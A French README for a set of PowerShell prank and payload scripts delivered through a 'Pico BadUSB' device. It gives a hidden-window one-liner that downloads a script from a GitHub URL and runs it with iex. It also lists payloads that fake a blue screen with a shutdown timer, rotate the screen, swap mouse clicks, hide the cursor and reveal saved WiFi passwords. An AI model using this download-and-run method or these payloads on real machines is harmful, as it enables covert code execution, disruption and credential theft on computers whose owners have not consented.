# Scripts

Scripts PowerShell executes a distance par le [Pico BadUSB](https://github.com/IziPop/Pico-BadUsb).

## Utilisation

Les scripts sont telecharges et executes via :
```powershell
powershell -w 1 -c "iex(irm https://raw.github.com/IziPop/scripts/main/NOM.ps1)"
```

## Scripts disponibles

| Script | Effet | Reversible |
|--------|-------|------------|
| `bsod.ps1` | Faux ecran bleu (Blue Screen) | Fermer la fenetre + annuler le timer d'arret (`shutdown /a` dans cmd) |
| `screen180.ps1` | Rotation ecran 180° | Lancer `screen360.ps1` |
| `screen360.ps1` | Remet l'ecran a l'endroit | - |
| `swapclick.ps1` | Inverse clic gauche/droit | Lancer `unswapclick.ps1` |
| `unswapclick.ps1` | Remet les clics normaux | - |
| `hidecursor.ps1` | Rend le curseur invisible | Lancer `showcursor.ps1` |
| `showcursor.ps1` | Restaure le curseur | - |
| `fakedesktop.ps1` | Screenshot du bureau en fond d'ecran + cache les icones | Clic droit bureau > Affichage > Afficher les elements du bureau |
| `wifi.ps1` | Affiche les mots de passe WiFi enregistres | - |

## Wallpapers

| Script | Image |
|--------|-------|
| `wallpaper-base.ps1` | Reset fond d'ecran Windows |
| `wallpaper-basetroll.ps1` | Reset ? |
| `wallpaper-louis.ps1` | Louis |
| `wallpaper-csm.ps1` | Chainsaw Man |
